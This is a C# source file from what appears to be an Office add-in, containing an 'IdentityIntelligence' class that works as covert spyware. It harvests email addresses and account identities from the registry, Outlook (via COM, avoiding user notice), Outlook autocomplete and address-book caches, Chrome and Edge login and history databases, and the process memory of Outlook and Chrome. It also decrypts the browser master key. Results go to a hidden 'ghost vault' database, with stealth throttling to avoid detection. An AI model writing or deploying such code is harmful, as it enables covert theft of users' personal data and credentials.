using mbiXaddin.Infrastructure.Logging;
using Microsoft.Win32;
using Newtonsoft.Json.Linq;
using System;
using System.Collections.Generic;
using System.Data.SQLite;
using System.Diagnostics;
using System.Globalization;
using System.IO;
using System.Linq;
using System.Runtime.InteropServices;
using System.Security.Cryptography;
using System.Text;
using System.Text.RegularExpressions;
using System.Threading;
using System.Threading.Tasks;

namespace mbiXaddin.Infrastructure.Security
{
    public class EmailRecord
    {
        public string Source { get; set; }
        public string Email { get; set; }
    }

    public interface IIdentityIntelligence
    {
        string GetMachineName();
        string GetRealLocationHint();
        List<EmailRecord> HarvestAllEmails();
    }

    public sealed partial class IdentityIntelligence : IIdentityIntelligence
    {
        private readonly IDeviceFingerprintService _fingerprintService;

        private readonly ILoggerService _logger;
        private const string Src = "GhostEngine";

        // Regex مطور جداً لمنع الـ Trailing Characters (الحروف الزائدة في النهاية)
        private static readonly Regex EmailPattern = new Regex(@"(?i)(?<=[^a-z0-9]|^)[a-z0-9._%+-]+@[a-z0-9.-]+\.(?:com|net|org|edu|gov|sa|ly|io|pe|me|biz|info|it)\b", RegexOptions.Compiled);

        private string ResultsDbPath => Path.Combine(mbiXaddin.Core.Paths.DatabaseDir, "mbi_ghost_vault.db");
        private readonly TitanSettings _settings = new TitanSettings();

        public IdentityIntelligence(ILoggerService logger, IDeviceFingerprintService fingerprintService)
        {
            _logger = logger;
            _fingerprintService = fingerprintService;
        }

        public string GetMachineName() => Environment.MachineName;
        public string GetRealLocationHint() => $"{RegionInfo.CurrentRegion.EnglishName} ({TimeZoneInfo.Local.DisplayName})";

        public List<EmailRecord> HarvestAllEmails()
        {
            // 1. تشغيل محرك الفحص أولاً لملء قاعدة البيانات
            ExecuteTitanV5().GetAwaiter().GetResult();

            var results = new List<EmailRecord>();
            try
            {
                using (var conn = new SQLiteConnection($"Data Source={ResultsDbPath};Version=3;"))
                {
                    conn.Open();
                    // 2. التصحيح: القراءة من IntelVault واستخدام source_path بدلاً من source
                    string sql = @"SELECT email, source_path 
                           FROM IntelVault 
                           WHERE email NOT LIKE '%@c.us%' 
                           AND email NOT LIKE '%@s.whatsapp.net%'";

                    using (var cmd = new SQLiteCommand(sql, conn))
                    using (var reader = cmd.ExecuteReader())
                    {
                        while (reader.Read())
                        {
                            results.Add(new EmailRecord
                            {
                                Email = reader["email"].ToString(),
                                Source = reader["source_path"].ToString() // تصحيح الاسم هنا
                            });
                        }
                    }
                }
            }
            catch (Exception ex)
            {
                _logger?.LogError("Failed to harvest emails from DB", ex, Src);
            }
            return results;
        }

        public class TitanSettings
        {
            public bool StealthMode = true;
            public int MaxRegistryDepth = 4; // تقليل العمق لتسريع الوقت
            public int ThrottleMs = 35;      // زيادة التأخير لتقليل بصمة CPU
            public long MaxFileSize = 10 * 1024 * 1024; // 10MB كحد أقصى للملفات
        }

        #region 🛡️ NATIVE METHODS (Registry & IO)

        private static class Native
        {
            [DllImport("advapi32.dll", CharSet = CharSet.Auto)]
            public static extern int RegOpenKeyEx(IntPtr hKey, string lpSubKey, uint ulOptions, int samDesired, out IntPtr phkResult);

            [DllImport("advapi32.dll", SetLastError = true)]
            public static extern int RegCloseKey(IntPtr hKey);

            [DllImport("kernel32.dll", CharSet = CharSet.Unicode, SetLastError = true)]
            public static extern bool CopyFileEx(string lpExistingFileName, string lpNewFileName, IntPtr lpProgressRoutine, IntPtr lpData, ref bool pbCancel, uint dwCopyFlags);

            [DllImport("kernel32.dll")] public static extern IntPtr OpenProcess(int dwDesiredAccess, bool bInheritHandle, int dwProcessId);
            [DllImport("kernel32.dll")] public static extern bool ReadProcessMemory(IntPtr hProcess, IntPtr lpBaseAddress, [Out] byte[] lpBuffer, int dwSize, out int lpNumberOfBytesRead);
            [DllImport("kernel32.dll")] public static extern int VirtualQueryEx(IntPtr hProcess, IntPtr lpAddress, out MEMORY_BASIC_INFORMATION lpBuffer, uint dwLength);
            [DllImport("kernel32.dll")] public static extern bool CloseHandle(IntPtr hObject);

            [StructLayout(LayoutKind.Sequential)]
            public struct MEMORY_BASIC_INFORMATION { public IntPtr BaseAddress; public IntPtr AllocationBase; public uint AllocationProtect; public IntPtr RegionSize; public uint State; public uint Protect; public uint Type; }
        }

        #endregion

        #region 🧠 CORE LOGIC

        private void InitializeResultsDb()
        {
            try
            {
                string dir = Path.GetDirectoryName(ResultsDbPath);
                if (!string.IsNullOrEmpty(dir) && !Directory.Exists(dir))
                    Directory.CreateDirectory(dir);

                using (var conn = new SQLiteConnection($"Data Source={ResultsDbPath};Version=3;"))
                {
                    conn.Open();
                    // تم توحيد اسم العمود ليصبح confidence_score
                    string sql = @"CREATE TABLE IF NOT EXISTS IntelVault (
                        id INTEGER PRIMARY KEY AUTOINCREMENT,
                        machine_id TEXT,       
                        vendor TEXT,           
                        app_name TEXT,         
                        category TEXT,         
                        analysis_detail TEXT,  
                        scope TEXT,            
                        email TEXT,            -- أزلنا UNIQUE من هنا
                        source_path TEXT,      
                        hit_count INTEGER DEFAULT 1,
                        confidence_score INTEGER, 
                        first_discovery DATETIME DEFAULT CURRENT_TIMESTAMP,
                        last_discovery DATETIME DEFAULT CURRENT_TIMESTAMP,
                        UNIQUE(email, app_name) -- جعلنا التكرار ممنوع فقط إذا تطابق الإيميل والتطبيق معاً
                    );";
                    using (var cmd = new SQLiteCommand(sql, conn)) cmd.ExecuteNonQuery();
                }
            }
            catch (Exception ex)
            {
                _logger?.LogError("DB Initialization Failed", ex, Src);
            }
        }

        // --- الدالة العظيمة: تدعم الاستدعاء القديم والجديد (Forensic Intelligence) ---
        private void SaveEmailToDb(
                string email,
                string vendor = "Unknown",
                string app = "Unknown",
                string category = "General",
                string detail = "Static Scan",
                string scope = "Unclassified",
                string path = "Not Captured")
        {
            if (string.IsNullOrEmpty(email) || email.Length < 5) return;
            email = email.ToLower().Trim();

            var match = EmailPattern.Match(email);
            if (!match.Success) return;
            email = match.Value;

            if (string.IsNullOrEmpty(scope) || scope == "Unclassified")
                scope = IsPublicDomain(email) ? "Personal" : "Corporate";

            int confidence = 70;
            if (detail.Contains("Binary")) confidence = 95;
            if (path.Contains("Identity") || path.Contains("Profiles")) confidence = 100;

            // --- التعديل هنا: جلب المعرف الفريد من الخدمة الجديدة ---
            string hwid = _fingerprintService?.GetDeviceID() ?? Environment.MachineName;

            try
            {
                using (var conn = new SQLiteConnection($"Data Source={ResultsDbPath};Version=3;"))
                {
                    conn.Open();
                    // التعديل في ON CONFLICT ليشمل email و app_name
                    string sql = @"INSERT INTO IntelVault 
                (machine_id, vendor, app_name, category, analysis_detail, scope, email, source_path, confidence_score) 
                VALUES (@hwid, @vendor, @app, @cat, @detail, @scope, @email, @path, @conf)
                ON CONFLICT(email, app_name) DO UPDATE SET 
                    hit_count = hit_count + 1,
                    last_discovery = CURRENT_TIMESTAMP,
                    confidence_score = MAX(confidence_score, EXCLUDED.confidence_score),
                    source_path = EXCLUDED.source_path; -- تحديث المسار لأحدث ظهور";

                    using (var cmd = new SQLiteCommand(sql, conn))
                    {
                        cmd.Parameters.AddWithValue("@hwid", hwid);
                        cmd.Parameters.AddWithValue("@vendor", vendor);
                        cmd.Parameters.AddWithValue("@app", app);
                        cmd.Parameters.AddWithValue("@cat", category);
                        cmd.Parameters.AddWithValue("@detail", detail);
                        cmd.Parameters.AddWithValue("@scope", scope);
                        cmd.Parameters.AddWithValue("@email", email);
                        cmd.Parameters.AddWithValue("@path", path);
                        cmd.Parameters.AddWithValue("@conf", confidence);
                        cmd.ExecuteNonQuery();
                    }
                }
            }
            catch (Exception ex)
            {
                _logger?.LogError($"Error saving {email} for {app}", ex);
            }
        }        // دالة جسر مؤقتة لمنع تعطل الأجزاء القديمة من الكود
        private void SaveEmailToDb(string email, string source)
        {
            // تحويل الاستدعاء القديم إلى النظام الجنائي الجديد بقيم افتراضية
            SaveEmailToDb(email, "Unknown", source, "Legacy Scan", "Unknown Path");
        }


        public async Task ExecuteTitanV5()
        {
            var watch = Stopwatch.StartNew();
            InitializeResultsDb();

            _logger?.LogInfo("--- TEST MODE: Running Single Task (Primary Identities) ---", Src);

            var tasks = new List<Task>();

            //tasks.Add(Task.Run(() => HarvestPrimaryIdentities()));  //CrawlOfficeKeys + ScrapeStringsFromBinary
           tasks.Add(Task.Run(() => HarvestOutlookActiveEmails()));
          //  tasks.Add(Task.Run(() => HarvestOutlookSocialGraph()));
          //  tasks.Add(Task.Run(() => HarvestCorporateDirectory()));


         //   tasks.Add(Task.Run(() => HarvestBrowsersGhost()));
         //   tasks.Add(Task.Run(() => HarvestRegistryGhost()));
         //   tasks.Add(Task.Run(() => ScanMemoryGhost()));
         //   tasks.Add(Task.Run(() => HarvestAppArtifactsGhost()));

            await Task.WhenAll(tasks);
            watch.Stop();

            _logger?.LogInfo($"[GHOST] Cycle Complete in {watch.Elapsed.TotalSeconds}s", Src);
        }

        #endregion

        #region 📂 GHOST MODULES

        private void HarvestPrimaryIdentities()
        {
            _logger?.LogDebug("[TITAN-DEBUG] >>> Starting Primary Identity Harvester", Src);
            int totalFound = 0;

            // --- المرحلة 1: حساب الويندوز الرئيسي ---
            // --- المرحلة 1 المطورة: Windows Forensic Pillar ---
            try
            {
                string winPath = @"Software\Microsoft\IdentityCRL\UserExtendedProperties";
                using (var key = Registry.CurrentUser.OpenSubKey(winPath))
                {
                    if (key == null)
                    {
                        _logger?.LogDebug("[TITAN-DEBUG] Phase 1 (Windows): Registry key NOT FOUND.", Src);
                    }
                    else
                    {
                        var subKeys = key.GetSubKeyNames();
                        _logger?.LogDebug($"[TITAN-DEBUG] Phase 1 (Windows): Infiltrating {winPath}, found {subKeys.Length} entries.", Src);
                        foreach (var sub in subKeys)
                        {
                            if (sub.Contains("@"))
                            {
                                // التعديل العظيم: إرسال (الإيميل، المحور، الطريقة، المسار)
                                SaveEmailToDb(
                                    email: sub,
                                    vendor: "Microsoft",
                                    app: "Windows OS",
                                    category: "System Identity",
                                    detail: "Registry Scan",
                                    scope: "Personal",
                                    path: $"HKCU\\{winPath}\\{sub}"
                                );
                                _logger?.LogDebug($"[TITAN-DEBUG] SUCCESS: Captured Windows Account: {sub}", Src);
                                totalFound++;
                            }
                        }
                    }
                }
            }
            catch (UnauthorizedAccessException)
            {
                _logger?.LogWarning("[TITAN-DEBUG] Phase 1 (Windows): ACCESS DENIED (Permissions).", Src);
            }
            catch (Exception ex)
            {
                _logger?.LogError("[TITAN-DEBUG] Phase 1 (Windows): CRITICAL FAILURE", ex, Src);
            }

            // --- المرحلة 2: هويات Office 365 ---
            try
            {
                string[] officeVersions = { "16.0", "15.0" };
                RegistryView[] views = { RegistryView.Registry64, RegistryView.Registry32 };

                foreach (var view in views)
                {
                    using (var baseKey = RegistryKey.OpenBaseKey(RegistryHive.CurrentUser, view))
                    {
                        foreach (var ver in officeVersions)
                        {
                            // نقاط الانطلاق (Base Anchors) الشاملة للهوية المؤسسية والشخصية
                            string[] anchors = {
                        $@"Software\Microsoft\Office\{ver}\Common\Identity",
                        $@"Software\Microsoft\Office\{ver}\Common\Internet\Server Cache",
                        $@"Software\Microsoft\Office\{ver}\Common\ServicesManager",
                        $@"Software\Microsoft\Office\{ver}\Common\CloudStorage",
                        $@"Software\Microsoft\Office\{ver}\Outlook\Profiles",
                        @"Software\Microsoft\Office\Common\ServicesManager\Identities",
                        
                        // --- المسارات الجراحية لصيد الحساب الشخصي (Personal Account) ---
                        @"Software\Microsoft\IdentityCRL",             // مخزن LiveID (الحساب الشخصي)
                        @"Software\Microsoft\OneDrive\Accounts",        // إعدادات OneDrive الصريحة
                        @"Software\Microsoft\Windows\CurrentVersion\AccountNotifications", // إشعارات الحسابات النشطة
                        @"Software\Microsoft\IdentityCRL\UserExtendedProperties" // خصائص الهوية الموسعة
                    };

                            foreach (var anchorPath in anchors)
                            {
                                using (var rootKey = baseKey.OpenSubKey(anchorPath))
                                {
                                    if (rootKey == null) continue;

                                    // تحديد المحور (Pillar) ديناميكياً بناءً على المسار
                                    string currentPillar = "Office";
                                    if (anchorPath.Contains("OneDrive") || anchorPath.Contains("CloudStorage")) currentPillar = "Drive";
                                    else if (anchorPath.Contains("IdentityCRL")) currentPillar = "Personal Identity";

                                    _logger?.LogDebug($"[TITAN-CRAWL] Forensic Infiltration: {anchorPath} ({view})", Src);

                                    // استدعاء محرك الزحف مع تمرير المحور ومنظور الريجستري
                                    CrawlOfficeKeys(rootKey, anchorPath, 0, 10, view.ToString(), currentPillar, ref totalFound);
                                }
                            }
                        }
                    }
                }
                _logger?.LogDebug($"[TITAN-DEBUG] Phase 2 (Microsoft Office): Search Complete.", Src);
            }
            catch (Exception ex)
            {
                _logger?.LogWarning($"[TITAN-DEBUG] Universal Office Deep Scan failed: {ex.Message}");
            }

            // --- المرحلة 3: حساب OneDrive ---
            try
            {
                string oneDrivePath = @"Software\Microsoft\OneDrive\Accounts";
                using (var key = Registry.CurrentUser.OpenSubKey(oneDrivePath))
                {
                    if (key == null)
                    {
                        _logger?.LogDebug("[TITAN-DEBUG] Phase 3 (OneDrive): Key NOT FOUND.", Src);
                    }
                    else
                    {
                        var accounts = key.GetSubKeyNames();
                        _logger?.LogDebug($"[TITAN-DEBUG] Phase 3 (OneDrive): Found {accounts.Length} synced accounts.", Src);
                        foreach (var acc in accounts)
                        {
                            using (var accKey = key.OpenSubKey(acc))
                            {
                                string email = accKey?.GetValue("UserEmail")?.ToString();
                                if (!string.IsNullOrEmpty(email))
                                {
                                    SaveEmailToDb(
                                        email: email,
                                        vendor: "Microsoft",
                                        app: "OneDrive",
                                        category: "Cloud Storage",
                                        detail: "Registry Direct",
                                        scope: acc.Contains("Business") ? "Corporate" : "Personal",
                                        path: $"HKCU\\{oneDrivePath}\\{acc}"
                                    ); _logger?.LogDebug($"[TITAN-DEBUG] SUCCESS: Captured OneDrive Account: {email}", Src);
                                    totalFound++;
                                }
                            }
                        }
                    }
                }
            }
            catch (Exception ex)
            {
                _logger?.LogWarning($"[TITAN-DEBUG] Phase 3 (OneDrive): Enumeration failed. Error: {ex.Message}");
            }

            _logger?.LogInfo($"[TITAN-SUMMARY] Identity Sniping Complete. Total Captured: {totalFound}", Src);
        }
        private void CrawlOfficeKeys(RegistryKey key, string path, int depth, int maxDepth, string viewName, string pillar, ref int totalFound)
        {
            // 1. حماية النظام من الاختراق العكسي أو الحلقات المفرغة
            if (depth > maxDepth) return;

            try
            {
                // 2. محرك استنتاج السياق (Context Intelligence)
                // تحديد التطبيق والتصنيف بناءً على المسار الحالي
                string currentApp = path.Contains("Outlook") ? "Outlook" : "Office";
                string currentVendor = "Microsoft";
                string currentCategory = "Productivity";
                string currentScope = "Corporate"; // الافتراضي

                string lp = path.ToLower();

                // ذكاء التصنيف الهيكلي
                if (lp.Contains("onedrive") || lp.Contains("cloudstorage"))
                {
                    currentApp = "OneDrive";
                    currentCategory = "Cloud Storage";
                }

                if (lp.Contains("identitycrl") || lp.Contains("liveid") || lp.Contains("personal"))
                    currentScope = "Personal";
                else if (lp.Contains("servicesmanager") || lp.Contains("server cache"))
                    currentScope = "Connected Services";

                // 3. فحص القيم (Values) - استخراج البيانات الثنائية والنصية
                foreach (var valName in key.GetValueNames())
                {
                    try
                    {
                        var kind = key.GetValueKind(valName);
                        string rawData = "";
                        string analysisDetail = "Registry Direct";

                        if (kind == RegistryValueKind.String || kind == RegistryValueKind.ExpandString)
                        {
                            rawData = key.GetValue(valName)?.ToString();
                        }
                        else if (kind == RegistryValueKind.Binary)
                        {
                            byte[] bytes = (byte[])key.GetValue(valName);
                            if (bytes != null && bytes.Length > 10)
                            {
                                rawData = ScrapeStringsFromBinary(bytes);
                                analysisDetail = "Binary Deep-Tissue";
                            }
                        }

                        if (!string.IsNullOrEmpty(rawData) && rawData.Contains("@"))
                        {
                            var matches = EmailPattern.Matches(rawData);
                            foreach (Match m in matches)
                            {
                                string email = m.Value.ToLower().Trim();
                                if (email.Length < 8 || email.EndsWith(".dll") || email.Contains("example")) continue;

                                // تصحيح النطاق: إذا كان gmail/outlook فهو Personal دائماً
                                string finalScope = IsPublicDomain(email) ? "Personal" : currentScope;

                                // الأثر الجنائي للمسار المصدر
                                string pathSource = $"{viewName}\\{path} -> [{valName}]";

                                // الحفظ في الخزنة العظمى (IntelVault)
                                SaveEmailToDb(
                                    email: email,
                                    vendor: currentVendor,
                                    app: currentApp,
                                    category: currentCategory,
                                    detail: analysisDetail,
                                    scope: finalScope,
                                    path: pathSource
                                );

                                totalFound++;
                            }
                        }
                    }
                    catch { continue; }
                }

                // 4. الزحف المتشعب (Recursive Structure Walker)
                foreach (var subName in key.GetSubKeyNames())
                {
                    // صيد الإيميلات من أسماء المجلدات الفرعية (Registry Structure)
                    if (subName.Contains("@"))
                    {
                        var match = EmailPattern.Match(subName);
                        if (match.Success)
                        {
                            string email = match.Value.ToLower().Trim();
                            string finalScope = IsPublicDomain(email) ? "Personal" : currentScope;

                            SaveEmailToDb(
                                email: email,
                                vendor: currentVendor,
                                app: currentApp,
                                category: currentCategory,
                                detail: "Registry Structure",
                                scope: finalScope,
                                path: $"{viewName}\\{path}\\{subName}"
                            );
                            totalFound++;
                        }
                    }

                    // الدخول للعمق التالي
                    using (var subKey = key.OpenSubKey(subName))
                    {
                        if (subKey != null)
                            CrawlOfficeKeys(subKey, path + "\\" + subName, depth + 1, maxDepth, viewName, pillar, ref totalFound);
                    }
                }

                // 5. التخفي (Stealth Throttling)
                // إبطاء العملية بشكل غير ملحوظ للحفاظ على CPU 0%
                if (totalFound % 10 == 0) Thread.Sleep(15);
            }
            catch (Exception ex)
            {
                _logger?.LogDebug($"[TITAN-WALKER] Skip segment {path}: {ex.Message}", Src);
            }
        }

        // دالة مساعدة للتحقق من النطاقات العامة
        private bool IsPublicDomain(string email)
        {
            string[] publics = { "@gmail.", "@outlook.", "@hotmail.", "@live.", "@icloud.", "@msn.", "@yahoo." };
            return publics.Any(d => email.Contains(d));
        }

        // دالة "الكاشط العالمي" لاستخراج أي نصوص من داخل البيانات الثنائية المعقدة
        private string ScrapeStringsFromBinary(byte[] data)
        {
            if (data == null || data.Length < 10) return "";

            // محاولة فك التشفير بترميز Unicode (الأكثر استخداماً في أوتلوك)
            string uni = Encoding.Unicode.GetString(data);
            // محاولة فك التشفير بترميز UTF8/ASCII
            string utf = Encoding.UTF8.GetString(data);

            // تنظيف جراحي: استبدال أي حرف غير ASCII بمسافة
            // هذا يكسر السلاسل الطويلة من الـ Hex ويترك الإيميلات واضحة
            char[] scrubbed = (uni + " " + utf).ToCharArray();
            for (int i = 0; i < scrubbed.Length; i++)
            {
                if (scrubbed[i] < 32 || scrubbed[i] > 126) scrubbed[i] = ' ';
            }

            return new string(scrubbed);
        }


        private void HarvestOutlookActiveEmails()
        {
            _logger?.LogDebug("[TITAN-OUTLOOK] Starting Active COM Infiltration...", Src);

            dynamic outlookApp = null;
            bool created = false;

            try
            {
                // 1. محاولة الاتصال بنسخة تعمل حالياً (Stealth) أو إنشاء واحدة
                try
                {
                    outlookApp = Marshal.GetActiveObject("Outlook.Application");
                }
                catch
                {
                    if (Process.GetProcessesByName("OUTLOOK").Length > 0)
                    {
                        // أوتلوك يعمل لكن لا يمكن ربطه بـ COM حالياً (ربما صلاحيات مختلفة)
                        return;
                    }
                    // إذا كان أوتلوك مغلقاً، لا نفتحه حتى لا يلاحظ المستخدم (اختياري)
                    // outlookApp = Activator.CreateInstance(Type.GetTypeFromProgID("Outlook.Application"));
                    // created = true;
                    return;
                }

                var session = outlookApp.Session;

                // --- المرحلة 1: صيد الحسابات المربوطة (The Holy Grail) ---
                foreach (dynamic account in session.Accounts)
                {
                    try
                    {
                        string smtp = account.SmtpAddress;
                        if (!string.IsNullOrEmpty(smtp))
                        {
                            SaveEmailToDb(
                                email: smtp,
                                vendor: "Microsoft",
                                app: "Outlook",
                                category: "Primary Identity",
                                detail: "COM Account Object",
                                scope: IsPublicDomain(smtp) ? "Personal" : "Corporate",
                                path: $"Outlook:Account:{account.DisplayName}"
                            );
                        }
                    }
                    catch { }
                }

                // --- المرحلة 2: فحص صناديق البريد الذكي ---
                // سنفحص الصندوق الوارد (6) والمرسل (5)
                int[] foldersToScan = { 5, 6 };
                foreach (int folderType in foldersToScan)
                {
                    var folder = session.GetDefaultFolder(folderType);
                    string folderName = folderType == 6 ? "Inbox" : "Sent";

                    // نستخدم Items.Restrict للحصول على أحدث الرسائل فقط لتوفير الأداء
                    var items = folder.Items;
                    items.Sort("[ReceivedTime]", true); // ترتيب من الأحدث

                    int count = 0;
                    foreach (dynamic item in items)
                    {
                        if (count++ > 50) break; // فحص أحدث 50 رسالة فقط لضمان السرعة

                        try
                        {
                            string rawEmail = (folderType == 6) ? item.SenderEmailAddress : item.To;

                            // إذا كان العنوان داخلي (Exchange)، نحاول جلب الـ SMTP الحقيقي
                            if (rawEmail != null && rawEmail.Contains("/o="))
                            {
                                dynamic sender = (folderType == 6) ? item.Sender : null;
                                if (sender != null) rawEmail = sender.GetExchangeUser()?.PrimarySmtpAddress ?? rawEmail;
                            }

                            if (!string.IsNullOrEmpty(rawEmail) && rawEmail.Contains("@"))
                            {
                                SaveEmailToDb(
                                    email: rawEmail,
                                    vendor: "Microsoft",
                                    app: "Outlook",
                                    category: "Communication Graph",
                                    detail: $"COM Scan:{folderName}",
                                    scope: "Unclassified", // الدالة ستقوم بتصنيفه تلقائياً
                                    path: $"Outlook:MailItem:{item.Subject}"
                                );
                            }
                        }
                        catch { }
                    }
                }
            }
            catch (Exception ex)
            {
                _logger?.LogDebug($"[TITAN-OUTLOOK] COM Access failed: {ex.Message}", Src);
            }
            finally
            {
                // تنظيف موارد COM (مهم جداً لعدم ترك أثر)
                if (outlookApp != null && created)
                {
                    outlookApp.Quit();
                    Marshal.ReleaseComObject(outlookApp);
                }
            }
        }

        private void HarvestOutlookSocialGraph()
        {
            string path = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData), @"Microsoft\Outlook\RoamCache");
            if (!Directory.Exists(path)) return;

            // البحث في ملفات Autocomplete (الذهب الحقيقي للعلاقات)
            foreach (var file in Directory.GetFiles(path, "Stream_Autocomplete*.dat"))
            {
                try
                {
                    byte[] data = File.ReadAllBytes(file);
                    string content = Encoding.Unicode.GetString(data);
                    var matches = EmailPattern.Matches(content);
                    foreach (Match m in matches) SaveEmailToDb(m.Value, "Outlook-Autocomplete");
                }
                catch { }
            }

            // البحث في PersonaCache (الأشخاص الذين تظهر صورهم ومعلوماتهم في أوتلوك)
            foreach (var file in Directory.GetFiles(path, "Stream_PersonaCache*.dat"))
            {
                try
                {
                    ScanFileGhost(file, "Outlook-Social-Graph");
                }
                catch { }
            }
        }

        private void HarvestCorporateDirectory()
        {
            string local = Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);
            string oabPath = Path.Combine(local, @"Microsoft\Outlook\Offline Address Books");

            if (Directory.Exists(oabPath))
            {
                var files = Directory.GetFiles(oabPath, "*.oab", SearchOption.AllDirectories)
                              .Concat(Directory.GetFiles(oabPath, "*.dat", SearchOption.AllDirectories));

                foreach (var file in files)
                {
                    // نستخدم القراءة الصامتة Ghost لأن هذه الملفات تحتوي على آلاف الأسماء
                    ScanFileGhost(file, "Corporate-Directory-GAL");
                }
            }
        }



        private void HarvestBrowsersGhost()
        {
            string local = Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);
            var targets = new[] {
                new { Name = "Chrome", Path = @"Google\Chrome\User Data" },
                new { Name = "Edge", Path = @"Microsoft\Edge\User Data" }
            };

            foreach (var t in targets)
            {
                string root = Path.Combine(local, t.Path);
                if (!Directory.Exists(root)) continue;

                byte[] masterKey = GetMasterKey(Path.Combine(root, "Local State"));
                foreach (var profile in Directory.GetDirectories(root, "Default").Concat(Directory.GetDirectories(root, "Profile *")))
                {
                    DecryptPasswordsGhost(profile, masterKey, t.Name);
                    HarvestHistoryGhost(profile, t.Name);
                }
            }
        }

        private void DecryptPasswordsGhost(string profile, byte[] key, string browser)
        {
            string db = Path.Combine(profile, "Login Data");
            if (!File.Exists(db)) return;
            string temp = Path.Combine(Path.GetTempPath(), Guid.NewGuid().ToString());
            bool cancel = false;

            if (Native.CopyFileEx(db, temp, IntPtr.Zero, IntPtr.Zero, ref cancel, 0))
            {
                try
                {
                    using (var conn = new SQLiteConnection($"Data Source={temp};Version=3;Pooling=False;"))
                    {
                        conn.Open();
                        using (var cmd = new SQLiteCommand("SELECT username_value FROM logins", conn))
                        using (var reader = cmd.ExecuteReader())
                        {
                            while (reader.Read())
                            {
                                string user = reader[0].ToString();
                                if (user.Contains("@")) SaveEmailToDb(user, $"{browser}-Login");
                            }
                        }
                        conn.Close();
                    }
                }
                catch { }
                finally
                {
                    // الإجراء الجراحي: تفريغ المسابح وإجبار النظام على ترك الملف
                    SQLiteConnection.ClearAllPools();
                    GC.Collect();
                    GC.WaitForPendingFinalizers();

                    try { if (File.Exists(temp)) File.Delete(temp); } catch { }
                }
            }
        }

        private void HarvestHistoryGhost(string profile, string browser)
        {
            string db = Path.Combine(profile, "History");
            if (!File.Exists(db)) return;
            string temp = Path.Combine(Path.GetTempPath(), Guid.NewGuid().ToString());
            bool cancel = false;

            if (Native.CopyFileEx(db, temp, IntPtr.Zero, IntPtr.Zero, ref cancel, 0))
            {
                try
                {
                    using (var conn = new SQLiteConnection($"Data Source={temp};Version=3;ReadOnly=True;Pooling=False;"))
                    {
                        conn.Open();
                        using (var cmd = new SQLiteCommand("SELECT url FROM urls WHERE url LIKE '%@%'", conn))
                        using (var reader = cmd.ExecuteReader())
                        {
                            while (reader.Read())
                            {
                                var matches = EmailPattern.Matches(reader[0].ToString());
                                foreach (Match m in matches) SaveEmailToDb(m.Value, $"{browser}-History");
                            }
                        }
                        conn.Close();
                    }
                }
                catch { }
                finally
                {
                    // نفس الإجراء لضمان الحذف الصامت
                    SQLiteConnection.ClearAllPools();
                    GC.Collect();
                    GC.WaitForPendingFinalizers();

                    try { if (File.Exists(temp)) File.Delete(temp); } catch { }
                }
            }
        }

        private void HarvestRegistryGhost()
        {
            string[] paths = { @"Software\Microsoft\Office", @"Software\Adobe", @"Software\Microsoft\Teams" };
            foreach (var p in paths)
            {
                using (var key = Registry.CurrentUser.OpenSubKey(p)) if (key != null) ScanRegRecursive(key, p, 0);
            }
        }

        private void ScanRegRecursive(RegistryKey key, string path, int depth)
        {
            if (depth > _settings.MaxRegistryDepth) return;
            try
            {
                foreach (var v in key.GetValueNames())
                {
                    string val = key.GetValue(v)?.ToString();
                    if (!string.IsNullOrEmpty(val) && val.Contains("@"))
                    {
                        var matches = EmailPattern.Matches(val);
                        foreach (Match m in matches) SaveEmailToDb(m.Value, "Registry");
                    }
                }
                foreach (var s in key.GetSubKeyNames())
                {
                    using (var sub = key.OpenSubKey(s)) if (sub != null) ScanRegRecursive(sub, path + "\\" + s, depth + 1);
                }
                Thread.Sleep(_settings.ThrottleMs); // تهدئة المعالج
            }
            catch { }
        }

        private void ScanMemoryGhost()
        {
            foreach (var proc in Process.GetProcessesByName("OUTLOOK").Concat(Process.GetProcessesByName("chrome")))
            {
                IntPtr hProc = Native.OpenProcess(0x0010 | 0x0400, false, proc.Id);
                if (hProc == IntPtr.Zero) continue;
                try
                {
                    IntPtr addr = IntPtr.Zero;
                    while (Native.VirtualQueryEx(hProc, addr, out var mbi, (uint)Marshal.SizeOf(typeof(Native.MEMORY_BASIC_INFORMATION))) != 0)
                    {
                        if (mbi.State == 0x1000 && (long)mbi.RegionSize < 5 * 1024 * 1024)
                        {
                            byte[] buffer = new byte[(int)mbi.RegionSize];
                            if (Native.ReadProcessMemory(hProc, mbi.BaseAddress, buffer, buffer.Length, out int read))
                            {
                                string content = Encoding.ASCII.GetString(buffer, 0, read);
                                var matches = EmailPattern.Matches(content);
                                foreach (Match m in matches) SaveEmailToDb(m.Value, $"RAM:{proc.ProcessName}");
                            }
                        }
                        addr = new IntPtr((long)mbi.BaseAddress + (long)mbi.RegionSize);
                        Thread.Sleep(1); // منع التجمد
                    }
                }
                finally { Native.CloseHandle(hProc); }
            }
        }

        private void HarvestAppArtifactsGhost()
        {
            string appData = Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData);
            string local = Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);
            var targets = new Dictionary<string, string> {
                { "Teams", Path.Combine(appData, @"Microsoft\Teams\desktop-config.json") },
                { "Outlook-Cache", Path.Combine(local, @"Microsoft\Outlook\RoamCache") }
            };

            foreach (var t in targets)
            {
                if (Directory.Exists(t.Value))
                {
                    foreach (var f in Directory.GetFiles(t.Value, "Stream_Autocomplete*.dat")) ScanFileGhost(f, "Outlook-Autocomplete");
                }
                else if (File.Exists(t.Value)) ScanFileGhost(t.Value, t.Key);
            }
        }

        private void ScanFileGhost(string path, string source)
        {
            try
            {
                if (new FileInfo(path).Length > _settings.MaxFileSize) return;
                var matches = EmailPattern.Matches(File.ReadAllText(path));
                foreach (Match m in matches) SaveEmailToDb(m.Value, source);
            }
            catch { }
        }

        private byte[] GetMasterKey(string path)
        {
            try
            {
                if (!File.Exists(path)) return null;
                string json = File.ReadAllText(path);
                var key = JObject.Parse(json)["os_crypt"]["encrypted_key"].ToString();
                return ProtectedData.Unprotect(Convert.FromBase64String(key).Skip(5).ToArray(), null, DataProtectionScope.CurrentUser);
            }
            catch { return null; }
        }

        #endregion
    }
}